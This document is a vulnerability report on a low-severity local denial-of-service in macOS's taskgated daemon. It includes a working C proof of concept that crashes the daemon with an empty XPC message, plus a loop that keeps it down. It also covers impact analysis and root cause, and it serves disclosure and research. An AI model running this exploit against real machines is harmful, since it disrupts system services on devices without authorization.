# Air M5: taskgated Crash DoS — Unprivileged, No Throttle

**Date:** 2026-03-13
**Severity:** LOW — 100% reproducible crash, no launchd throttle, but process execution unaffected
**Target:** MacBook Air M5 (T8142), macOS 26.3.1 (25D2128)
**Tools:** `taskgated_crash_poc`
**CVSS:** 3.3 (Low) — AV:L/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L

## Summary

`/usr/libexec/taskgated` (com.apple.taskgated) crashes on **any empty XPC message** sent from an unprivileged process. The crash is:
- **100% reproducible** (33/33 attempts)
- **~300μs per crash** (single XPC message, no payload)
- **No launchd throttle** — 20 rapid crashes succeed without rate limiting
- **Creates infinite crash loop** — launchd restarts taskgated, but it immediately crashes on the next message

## Reproduction

### Minimal PoC
```c
#include <xpc/xpc.h>
#include <dispatch/dispatch.h>

int main(void) {
    xpc_connection_t conn = xpc_connection_create_mach_service(
        "com.apple.taskgated", NULL, 0);
    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
    xpc_connection_resume(conn);

    xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
    xpc_connection_send_message_with_reply(conn, msg,
        dispatch_get_global_queue(0, 0),
        ^(xpc_object_t reply) {
            // reply == XPC_ERROR_CONNECTION_INTERRUPTED (crash)
        });

    sleep(1);
    return 0;
}
```

Compile: `clang -o taskgated_crash taskgated_crash.c -framework Foundation`

### Sustained DoS
A simple loop calling the above keeps taskgated permanently crashed:
```c
while (1) {
    crash_taskgated();
    usleep(50000); // 50ms
}
```

## Detailed Findings

### Crash Characteristics

| Metric | Value |
|--------|-------|
| Trigger | Empty XPC dictionary to com.apple.taskgated |
| Crash time | 207-554 μs (avg ~350μs) |
| Reproduction rate | 100% (33/33) |
| launchd restart | Immediate (no throttle) |
| Rate limiting | NONE |
| Crash type | XPC_ERROR_CONNECTION_INTERRUPTED |

### Restart Behavior

Test 2 (restart timing) revealed taskgated is caught in an **infinite crash-restart loop**:
- Crash → launchd restarts → our pending connection triggers crash → restart → ...
- Even after 5+ seconds, reconnecting still crashes the restarted instance
- launchd does NOT apply throttling despite 20+ rapid crashes

The infinite loop happens because:
1. Our XPC connection is queued in the Mach port
2. launchd restarts taskgated and re-registers its Mach port
3. Pending connections from other processes (or new ones from us) crash the new instance

### Impact Assessment

**Process launching is UNAFFECTED:**
- `/usr/bin/true`: completes in 1.3-6.4ms during active crash
- `/usr/bin/uname`: completes in 2.1ms during active crash
- 5 rapid process launches all succeed during crash window

**taskgated's role:**
- Validates `task_for_pid` authorization (controls debugger attach)
- Enforces some code signing policy checks
- Is NOT in the critical path for standard process execution

**What MIGHT be affected (untested):**
- `task_for_pid` calls from debuggers (lldb, dtrace)
- Custom code signing policy checks
- Some XPC service validation

### launchd Configuration

```
program = /usr/libexec/taskgated
minimum runtime = 10
exit timeout = 5
runs = 1  (increments with each crash)
```

The `minimum runtime = 10` should theoretically throttle restarts, but it doesn't prevent the crash loop since each restart takes <1s before the next crash.

## Root Cause Analysis

taskgated expects structured XPC messages with specific keys (likely a task port, PID, or signing info request). When it receives an empty dictionary, it likely dereferences a NULL key lookup result.

The crash is in the message handler, not in connection setup — any message format that lacks the expected keys will crash it.

## Security Assessment

**Low severity because:**
1. Process execution works without taskgated
2. The kernel enforces code signing independently
3. launchd immediately restarts the service
4. No information disclosure or privilege escalation

**Concerning aspects:**
1. No launchd throttle on 20+ rapid crashes
2. Unprivileged DoS of a system daemon
3. May affect debugging tools (task_for_pid validation)
4. Sustained crash loop keeps taskgated permanently unavailable

## Comparison with Neo

taskgated is identical binary on both platforms. Same crash expected on:
- MacBook Neo (A18 Pro / T8140)
- All macOS 26 devices
- Not applicable to iOS (different code signing architecture)
